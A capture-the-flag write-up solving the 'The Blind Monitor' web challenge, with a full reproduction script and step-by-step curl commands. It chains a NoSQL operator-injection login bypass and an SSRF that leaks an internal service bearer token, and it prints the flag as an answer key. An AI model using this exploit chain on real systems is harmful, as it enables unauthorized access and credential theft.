
# The Blind Monitor — Flag, Simple Reproduction, Screenshots
  
**Challenge:** The Blind Monitor — Web, 100 pts  
**Target:** `http://18.61.98.200:5000`  
**Platform:** AetherWatch Operations Portal (`AetherGrid Systems`)
  
## Flag
  
```text
RAITCTF{7h3_8l1nd_M0n170r-c5z8QmRGI9BNgwsq1hONa9FFmxCtSZfcS3C3qC6QZ5QI2rpB}
```
  
---
  
## Recon: open ports and services
  
Command used:
  
```bash
nmap -Pn -sT -sV --version-light -p 22,5000 18.61.98.200
```
  
Result:
  
```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    nginx 1.27.5
```
  
- **22/tcp** — SSH (`OpenSSH 9.6p1`); not needed for the web challenge.
- **5000/tcp** — HTTP web application (`nginx 1.27.5`); this is **The Blind Monitor** target.
- **80/tcp** and **443/tcp** — closed; there is no web app on the standard HTTP/HTTPS ports.
  
The web app is therefore:
  
```text
http://18.61.98.200:5000/
```
  
A plain `curl` request is rejected by nginx with `403 Forbidden`. Requests must use a browser-style `User-Agent`:
  
```bash
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -A "$UA" http://18.61.98.200:5000/ | head -12
```
  
The page is titled **AetherWatch — Operations Portal**. Its login JavaScript posts to `/api/crimsonfox/login`.
  

  
  
---
  
## Option A — Easiest way: one command
  
You only need `bash`, `curl`, and `python3`. No extra packages are required.

Save This code in `blind-monitor.sh`

```bash
#!/usr/bin/env bash
# Reproduce The Blind Monitor (Web, 100 pts) from scratch.
# Requires: bash, curl, python3.
set -euo pipefail
  
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
BASE="${TARGET:-http://18.61.98.200:5000}"
WORK="$HERE/blind-monitor-work/repro"
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
COOKIE="$WORK/cookies.txt"
  
step() { printf '\n=== %s ===\n' "$*"; }
  
for tool in curl python3; do
  command -v "$tool" >/dev/null 2>&1 || { echo "ERROR: $tool is required." >&2; exit 1; }
done
  
rm -rf "$WORK"
mkdir -p "$WORK"
  
step "1/5 Log in with a NoSQL operator-injection payload"
curl -sS -A "$UA" -c "$COOKIE" -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' \
  "$BASE/api/crimsonfox/login" -o "$WORK/login.json"
python3 -m json.tool "$WORK/login.json"
python3 - "$WORK/login.json" <<'PY'
import json, sys
data = json.load(open(sys.argv[1]))
assert data.get("status") == "authenticated", "login bypass failed"
print(f"Session user: {data['user']['username']} ({data['user']['role']})")
PY
  
step "2/5 Check the protected incident record"
curl -sS -A "$UA" -b "$COOKIE" "$BASE/api/obsidianbear/incident" -o "$WORK/incident.json"
python3 -m json.tool "$WORK/incident.json"
  
step "3/5 Resolve the Redfish EventService and find the internal callback"
curl -sS -A "$UA" -b "$COOKIE" -H 'Content-Type: application/json' \
  -d '{"resource":"/redfish/v1/EventService"}' \
  "$BASE/api/blackraven/redfish/resolve" -o "$WORK/event_service.json"
python3 -m json.tool "$WORK/event_service.json"
  
step "4/5 Point the resolver at the internal callback (SSRF)"
CB_URL="$(python3 - "$WORK/event_service.json" <<'PY'
import json, sys
print(json.load(open(sys.argv[1]))["Destination"])
PY
)"
# The resolver fetches this URL server-side. The callback echoes the
# integration service's request headers, including its Authorization token.
PAYLOAD="$(python3 - "$CB_URL" <<'PY'
import json, sys
print(json.dumps({"resource": sys.argv[1]}))
PY
)"
curl -sS -A "$UA" -b "$COOKIE" -H 'Content-Type: application/json' \
  -d "$PAYLOAD" "$BASE/api/blackraven/redfish/resolve" -o "$WORK/ssrf.json"
python3 -m json.tool "$WORK/ssrf.json"
  
TOKEN="$(python3 - "$WORK/ssrf.json" <<'PY'
import json, sys
auth = json.load(open(sys.argv[1]))["upstream_response"]["received"]["authorization"]
assert auth.startswith("Bearer "), "authorization header missing"
print(auth.split(" ", 1)[1])
PY
)"
echo "Hardware service token: $TOKEN"
  
step "5/5 Release the sealed incident record from ObsidianBear"
curl -sS -A "$UA" -b "$COOKIE" \
  -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{}' \
  "$BASE/api/obsidianbear/vault" -o "$WORK/vault.json"
python3 -m json.tool "$WORK/vault.json"
  
FLAG="$(python3 - "$WORK/vault.json" <<'PY'
import json, sys
print(json.load(open(sys.argv[1]))["flag"])
PY
)"
printf '\nFLAG: %s\n' "$FLAG"
```

Run :
  
```bash
bash CTF/reproduce-blind-monitor.sh
```
  
The script performs the full chain and ends with:
  
```text
FLAG: RAITCTF{7h3_8l1nd_M0n170r-c5z8QmRGI9BNgwsq1hONa9FFmxCtSZfcS3C3qC6QZ5QI2rpB}
```
  
  
---
  
## Option B — Manual reproduction, one copy-paste at a time
  
**How to use this guide:** open one terminal and run each code block in order. Wait for a block to finish before starting the next one. Run everything in the same terminal session so the variables and `cookies.txt` are still available.
  
You need `curl` and `python3` (`python3 -m json.tool` is used only to pretty-print JSON).
  
### Step 1 — Set the target and use a browser User-Agent
  
```bash
BASE='http://18.61.98.200:5000'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
  
curl -sS -A "$UA" "$BASE/" | head -12
```
  
Expected:
  
```html
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>AetherWatch — Operations Portal</title>
```
  
> The target rejects a raw `curl` User-Agent with **403 Forbidden**. Passing `-A "$UA"` makes the request look like a normal browser and returns 200.
  
### Step 2 — Bypass the login with a NoSQL operator-injection payload
  
The login API expects JSON with `username` and `password`. Instead of strings, send objects using the MongoDB operator `$ne` ("not equal"). `{"$ne": null}` is true for any existing value, so the query matches the first user without needing a password.
  
```bash
curl -sS -A "$UA" -c cookies.txt \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}' \
  "$BASE/api/crimsonfox/login"
```
  
Expected:
  
```json
{"status":"authenticated","user":{"display":"Shift Operator","role":"operator","username":"operator"}}
```
  
`-c cookies.txt` saves the authenticated session cookie. Later requests use `-b cookies.txt` to send it.
  
### Step 3 — Find out what is protecting the flag
  
```bash
curl -sS -A "$UA" -b cookies.txt "$BASE/api/obsidianbear/incident" | python3 -m json.tool
```
  
Expected:
  
```json
{
    "access": "restricted",
    "incident": "AG-IR-2026-117",
    "note": "Present the hardware service authorization to retrieve the sealed incident record.",
    "title": "Unusual Hardware Gateway Activity"
}
```
  
So the protected vault wants a **hardware service authorization** token.
  
### Step 4 — Ask the Redfish integration for its EventService
  
The BlackRaven service exposes a Redfish-like resolver at `/api/blackraven/redfish/resolve`. Resolve the EventService resource:
  
```bash
curl -sS -A "$UA" -b cookies.txt \
  -H 'Content-Type: application/json' \
  -d '{"resource":"/redfish/v1/EventService"}' \
  "$BASE/api/blackraven/redfish/resolve" | python3 -m json.tool
```
  
Expected (important fields shown):
  
```json
{
    "@odata.id": "/redfish/v1/EventService",
    "@odata.type": "#EventService.v1_8_0.EventService",
    "Context": "AetherWatch-HW-Integration",
    "Destination": "http://127.0.0.1:9009/redfish/callback",
    "Id": "EventService",
    "Name": "Hardware Event Service",
    "ServiceEnabled": true,
    "Subscriptions": {
        "@odata.id": "/redfish/v1/EventService/Subscriptions"
    }
}
```
  
The `Destination` is an internal loopback address: `http://127.0.0.1:9009/redfish/callback`.
  
### Step 5 — Exploit the resolver with SSRF to leak the service token
  
The resolver accepts a full `http://` URL, not just `/redfish/...` paths. Point it at the internal EventService callback:
  
```bash
curl -sS -A "$UA" -b cookies.txt \
  -H 'Content-Type: application/json' \
  -d '{"resource":"http://127.0.0.1:9009/redfish/callback"}' \
  "$BASE/api/blackraven/redfish/resolve" | python3 -m json.tool
```
  
Expected:
  
```json
{
    "integration": "hardware-callback",
    "upstream_response": {
        "@odata.context": "AetherWatch.CallbackReceiver",
        "note": "Hardware integration callback acknowledged.",
        "received": {
            "authorization": "Bearer svc-WKATH7_1E55GpVFciSeTirq0N6yInRMJ",
            "method": "GET",
            "path": "/redfish/callback"
        }
    },
    "upstream_status": 200
}
```
  
The server-side request carried the integration service's `Authorization` header, and the callback echoed it back:
  
```text
svc-WKATH7_1E55GpVFciSeTirq0N6yInRMJ
```
  
> If your session returns a different token, copy the value after `Bearer ` from your own Step 5 output.
  
### Step 6 — Use the token to release the sealed record
  
```bash
curl -sS -A "$UA" -b cookies.txt \
  -H 'Authorization: Bearer svc-WKATH7_1E55GpVFciSeTirq0N6yInRMJ' \
  -H 'Content-Type: application/json' -d '{}' \
  "$BASE/api/obsidianbear/vault" | python3 -m json.tool
```
  
Expected:
  
```json
{
    "flag": "RAITCTF{7h3_8l1nd_M0n170r-c5z8QmRGI9BNgwsq1hONa9FFmxCtSZfcS3C3qC6QZ5QI2rpB}",
    "incident": "AG-IR-2026-117",
    "record": "Sealed incident record released to authorized service.",
    "team": "web-the-blind-monitor-rait-ctf-2026-slot-122"
}
```
  
### Step 7 — Final answer
  
```text
RAITCTF{7h3_8l1nd_M0n170r-c5z8QmRGI9BNgwsq1hONa9FFmxCtSZfcS3C3qC6QZ5QI2rpB}
```
  
---
  # Images
![[Pasted image 20261229184147.png]]

![[Pasted image 20261229184249.png]]

![[Pasted image 20261229184314.png]]

![[Pasted image 20261229184335.png]]